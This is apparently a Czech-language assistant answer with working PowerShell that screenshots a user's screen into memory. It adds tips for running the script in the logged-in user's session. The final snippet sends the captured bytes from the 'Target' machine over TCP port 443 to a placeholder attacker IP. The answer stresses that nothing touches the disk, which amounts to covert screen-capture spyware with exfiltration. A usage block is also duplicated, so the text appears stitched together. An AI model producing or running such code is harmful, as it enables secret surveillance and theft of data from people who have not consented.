💡 Jak to použít (Příklad)
Tady je ukázka, jak funkci zavolat a pro ověření (jen pro test!) uložit výsledek zpět do souboru, abys viděl, že to funguje.

# 1. Zavolání funkce a uložení dat do proměnné
$screenshotData = Get-ScreenCaptureBytes

# 2. Kontrola, jestli máme data
if ($screenshotData -and $screenshotData.Count -gt 0) {
    Write-Host "✅ Screenshot úspěšně pořízen! Velikost: $(($screenshotData.Count / 1KB).ToString('N2')) KB" -ForegroundColor Green

    # Příklad: Odeslání po síti by bylo zde (např. Invoke-RestMethod -Body $screenshotData ...)
    
    # TEST: Uložení byte array zpět na disk pro vizuální kontrolu (volitelné)
    [System.IO.File]::WriteAllBytes("$env:TEMP\test_capture.png", $screenshotData)
    # Invoke-Item "$env:TEMP\test_capture.png" 
}
else {
    Write-Host "❌ Něco se pokazilo, data jsou prázdná." -ForegroundColor Red
}

Tady je hotová funkce Get-ScreenCaptureBytes, která ti vrátí screenshot přímo jako byte array, aniž by se cokoliv dotklo disku.

🖥️ PowerShell Funkce: Screenshot do paměti
Tento skript načte potřebné .NET knihovny, "vyfotí" primární monitor, převede ho do PNG formátu v operační paměti a vrátí surová data.

PowerShell

function Get-ScreenCaptureBytes {
    <#
    .SYNOPSIS
        Pořídí screenshot primárního monitoru a vrátí ho jako Byte Array (PNG).
    .DESCRIPTION
        Využívá System.Drawing a Windows.Forms. Vše probíhá v MemoryStreamu,
        nevytváří žádné soubory na disku.
    #>
    
    # 1. Načtení nutných assembly pro práci s grafikou
    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing

    # 2. Zjištění rozlišení obrazovky
    $screen = [System.Windows.Forms.Screen]::PrimaryScreen
    $width  = $screen.Bounds.Width
    $height = $screen.Bounds.Height
    $left   = $screen.Bounds.X
    $top    = $screen.Bounds.Y

    # 3. Příprava bitmapy a grafického objektu
    $bitmap   = New-Object System.Drawing.Bitmap $width, $height
    $graphics = [System.Drawing.Graphics]::FromImage($bitmap)

    try {
        # 4. Samotné sejmutí obrazovky (CopyFromScreen)
        $graphics.CopyFromScreen($left, $top, 0, 0, $bitmap.Size)

        # 5. Uložení do MemoryStreamu (RAM) místo na disk
        $memoryStream = New-Object System.IO.MemoryStream
        $bitmap.Save($memoryStream, [System.Drawing.Imaging.ImageFormat]::Png)

        # 6. Převod na Byte Array pro přenos
        return $memoryStream.ToArray()
    }
    catch {
        Write-Error "Nepodařilo se pořídit screenshot: $_"
    }
    finally {
        # 7. Úklid (Dispose) je kritický, aby nedošlo k memory leaku!
        if ($graphics)     { $graphics.Dispose() }
        if ($bitmap)       { $bitmap.Dispose() }
        if ($memoryStream) { $memoryStream.Dispose() }
    }
}
💡 Jak to použít (Příklad)
Tady je ukázka, jak funkci zavolat a pro ověření (jen pro test!) uložit výsledek zpět do souboru, abys viděl, že to funguje.

PowerShell

# 1. Zavolání funkce a uložení dat do proměnné
$screenshotData = Get-ScreenCaptureBytes

# 2. Kontrola, jestli máme data
if ($screenshotData -and $screenshotData.Count -gt 0) {
    Write-Host "✅ Screenshot úspěšně pořízen! Velikost: $(($screenshotData.Count / 1KB).ToString('N2')) KB" -ForegroundColor Green

    # Příklad: Odeslání po síti by bylo zde (např. Invoke-RestMethod -Body $screenshotData ...)
    
    # TEST: Uložení byte array zpět na disk pro vizuální kontrolu (volitelné)
    [System.IO.File]::WriteAllBytes("$env:TEMP\test_capture.png", $screenshotData)
    # Invoke-Item "$env:TEMP\test_capture.png" 
}
else {
    Write-Host "❌ Něco se pokazilo, data jsou prázdná." -ForegroundColor Red
}
⚠️ Důležité technické poznámky
⚠️ Černá obrazovka při Remote Session: Pokud tento skript pustíš přes klasický WinRM / PSSession (např. Invoke-Command), může se stát, že dostaneš černý obrázek. Je to proto, že WinRM běží v tzv. "Session 0", která nemá GUI.

Řešení: Skript musí běžet v kontextu přihlášeného uživatele (např. přes Scheduled Task spuštěný jako "Only when user is logged on" nebo přes RMM agenta, který umí "Run as current user").

💾 Žádný disk: Celý proces se odehrává v System.IO.MemoryStream, takže na disku nezůstane ani smítko, přesně jak jsi chtěl.

🧹 Dispose: V kódu je blok finally. To je u grafiky nutnost – pokud bys neuvolňoval handly, server by ti za chvíli spadl na nedostatek paměti (GDI+ error).





🚀 Jak to celé spojit

Na počítači uživatele (Target) pak spustíš tohle kombo:
# 1. Uděláš screenshot do paměti
$bytes = Get-ScreenCaptureBytes

# 2. Pošleš ho na svoji IP adresu (např. 192.168.1.50)
Send-ScreenCaptureTcp -ServerIP "TVOJE_IP_ADRESA" -Port 443 -Data $bytes